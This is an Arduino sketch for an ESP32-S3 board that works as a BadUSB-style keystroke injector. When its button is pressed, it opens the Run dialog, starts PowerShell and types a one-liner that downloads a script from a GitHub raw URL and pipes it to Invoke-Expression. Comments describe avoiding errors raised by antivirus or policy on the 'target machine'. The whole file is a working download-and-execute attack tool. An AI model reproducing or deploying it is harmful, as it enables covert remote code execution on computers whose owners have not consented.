#include "USB.h"
#include "USBHIDKeyboard.h"

#define RGB_PIN    48   // DevKitC-1 v1.1 ใช้ 38
#define ARM_BUTTON 0    // ปุ่ม BOOT

// แก้เป็น repo ของตัวเอง (ต้องเป็น public repo)
#define SCRIPT_URL "https://raw.githubusercontent.com/KittipoomNaknut/Naknut-Service/main/scripts/intro.ps1"

// เปิด PowerShell เปล่าก่อน แล้วค่อยพิมพ์บรรทัดนี้ในหน้าต่าง:
// ถ้าใส่ทั้งคำสั่งใน Win+R เครื่องที่มี AV/policy จะขึ้น "Windows cannot access the specified device"
const char PS_LINE[] =
  "[Net.ServicePointManager]::SecurityProtocol='Tls12';"
  "irm '" SCRIPT_URL "'|iex";   // raw.githubusercontent caches ~5 min and ignores query strings

USBHIDKeyboard Keyboard;

void setColor(uint8_t r, uint8_t g, uint8_t b) {
  rgbLedWrite(RGB_PIN, r / 6, g / 6, b / 6);
}

void runLauncher() {
  setColor(255, 120, 0);                 // ORANGE: เปิด Run
  Keyboard.press(KEY_LEFT_GUI); Keyboard.press('r');
  delay(50); Keyboard.releaseAll();
  delay(800);
  Keyboard.println("powershell");
  delay(2500);                           // รอหน้าต่าง PowerShell

  Keyboard.press(KEY_LEFT_GUI); Keyboard.press(KEY_UP_ARROW);   // maximize
  delay(50); Keyboard.releaseAll();
  delay(700);

  setColor(150, 0, 255);                 // PURPLE: พิมพ์บรรทัดเดียว
  Keyboard.println(PS_LINE);

  setColor(0, 255, 0);                   // GREEN: เครื่องเป้าหมายรับช่วงต่อ
}

void setup() {
  pinMode(ARM_BUTTON, INPUT_PULLUP);
  setColor(0, 0, 255);
  Keyboard.begin();
  USB.begin();
  delay(2000);
  setColor(255, 255, 255);               // WHITE: armed
}

void loop() {
  static bool done = false;
  if (!done && digitalRead(ARM_BUTTON) == LOW) {
    delay(30);
    if (digitalRead(ARM_BUTTON) == LOW) { runLauncher(); done = true; }
  }
}
